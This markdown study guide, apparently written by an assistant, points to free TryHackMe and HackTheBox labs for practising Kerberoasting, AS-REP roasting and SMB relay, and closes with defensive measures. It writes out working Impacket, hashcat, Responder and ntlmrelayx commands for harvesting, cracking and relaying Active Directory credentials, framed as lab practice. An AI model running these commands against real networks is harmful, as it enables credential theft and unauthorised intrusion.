# Free Online Labs — Kerberoasting, AS-REP Roasting, SMB Relay

No free cloud tier was available (AWS free plan restricted; Azure student + free account
both denied). So these three attacks are practiced on free/ready-made online AD labs
instead of a self-hosted lab. Your WSL already has the attacker tools
(Impacket, Responder) — you connect to the lab with OpenVPN and attack from WSL.

## 1 & 2 — Kerberoasting + AS-REP Roasting (FREE)

### TryHackMe: Attacktive Directory
https://tryhackme.com/room/attacktivedirectory
Free room, covers enumeration, AS-REP roasting, and Kerberoasting against a real DC.

### TryHackMe: VulnNet: Roasted
https://tryhackme.com/room/vulnnetroasted
Free room, AS-REP roasting then Kerberoasting.

### How to connect (free account, no AttackBox needed)
1. Make a free TryHackMe account, start the room, download your OpenVPN config.
2. In WSL:
   ```bash
   sudo apt install -y openvpn          # if not present
   sudo openvpn /path/to/your-thm.ovpn  # keep this running
   ```
3. From another WSL shell, attack the room's target IP with your installed Impacket:

   AS-REP roasting (find users not requiring pre-auth, get crackable hash):
   ```bash
   impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip <TARGET_IP> -no-pass -format hashcat
   ```
   Kerberoasting (request service tickets for SPN accounts):
   ```bash
   impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <TARGET_IP> -request -outputfile kerb.txt
   ```
4. Crack the hashes:
   ```bash
   hashcat -m 18200 asrep.txt rockyou.txt    # AS-REP (etype 23)
   hashcat -m 13100 kerb.txt  rockyou.txt    # Kerberoast TGS (RC4)
   ```

## 3 — SMB Relay (no clean free online room)
SMB relay needs a multi-host network + a victim that authenticates, so a ready-made free
online room is hard to find. Options, best first:
- **HackTheBox Academy — NTLM Relay Attacks** (check if free / cube-gated):
  https://academy.hackthebox.com/course/preview/ntlm-relay-attacks
- **One short paid session on AWS** (your account + creds already work): deploy GOAD-Light
  for ~an hour (~$0.40), do the relay, then destroy. Just say the word and I'll fix the
  jumpbox instance type and deploy.
- **Self-study walkthrough** (concept + commands), relay flow with your installed tools:
  ```bash
  # In Responder.conf set SMB = Off and HTTP = Off so auth is relayed, not captured
  sudo python3 /opt/Responder/Responder.py -I <iface>     # poisons, passes auth through
  impacket-ntlmrelayx -tf targets.txt -smb2support         # relays to SMB-signing-off hosts
  ```

## Defenses (for the write-up)
- Kerberoast: strong/managed service-account passwords (gMSA), AES-only, monitor TGS-REQ.
- AS-REP: don't set "Do not require Kerberos pre-authentication"; alert on it.
- SMB relay: enforce SMB signing, disable NTLM where possible, restrict NTLM.
